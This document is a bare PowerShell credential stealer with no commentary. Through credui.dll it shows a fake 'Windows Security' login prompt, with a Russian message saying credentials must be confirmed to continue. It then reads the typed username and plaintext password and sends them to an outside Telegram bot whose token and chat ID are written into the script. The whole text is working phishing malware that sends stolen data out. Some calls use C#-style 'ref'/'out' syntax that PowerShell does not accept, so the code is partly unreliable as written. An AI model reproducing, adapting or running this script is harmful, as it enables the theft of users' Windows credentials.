$def = @'
[StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)]
public struct C { public uint s; public IntPtr h; public string t; public string m; public IntPtr b; public bool f; }
public class W {
    [DllImport("credui.dll",CharSet=CharSet.Unicode)]
    public static extern int CredUIPromptForWindowsCredentials(ref C info, int authError, ref uint authPackage, IntPtr InAuthBuffer, uint InAuthSize, out IntPtr OutAuthBuffer, out uint OutAuthSize, ref bool save, int flags);
    [DllImport("credui.dll")]
    public static extern bool CredUnPackAuthenticationBuffer(int dwFlags, IntPtr pAuthBuffer, uint cbAuthBuffer, System.Text.StringBuilder pszUserName, ref int pcchMaxUserName, System.Text.StringBuilder pszDomainName, ref int pcchMaxDomainName, System.Text.StringBuilder pszPassword, ref int pcchMaxPassword);
}
'@
Add-Type -TypeDefinition $def
$i = New-Object C; $i.s = 40; $i.t = 'Windows Security'; $i.m = 'Для продолжения работы требуется подтверждение учетных данных.';
$p=0;$o=0;$os=0;$s=$false;
[W]::CredUIPromptForWindowsCredentials(ref $i, 0, ref $p, 0, 0, out $o, out $os, ref $s, 1)
$u=New-Object System.Text.StringBuilder 100; $d=New-Object System.Text.StringBuilder 100; $pw=New-Object System.Text.StringBuilder 100;
if([W]::CredUnPackAuthenticationBuffer(0, $o, $os, $u, [ref]100, $d, [ref]100, $pw, [ref]100)){
    $msg = "User: $($u.ToString())`nPass: $($pw.ToString())"
    Invoke-RestMethod -Uri "https://api.telegram.org/bot8456086614:AAEORuZmFI5jxCMe1VKNtnHFkc1Horzj--c/sendMessage" -Method Post -Body @{chat_id='5758126711'; text=$msg}
}
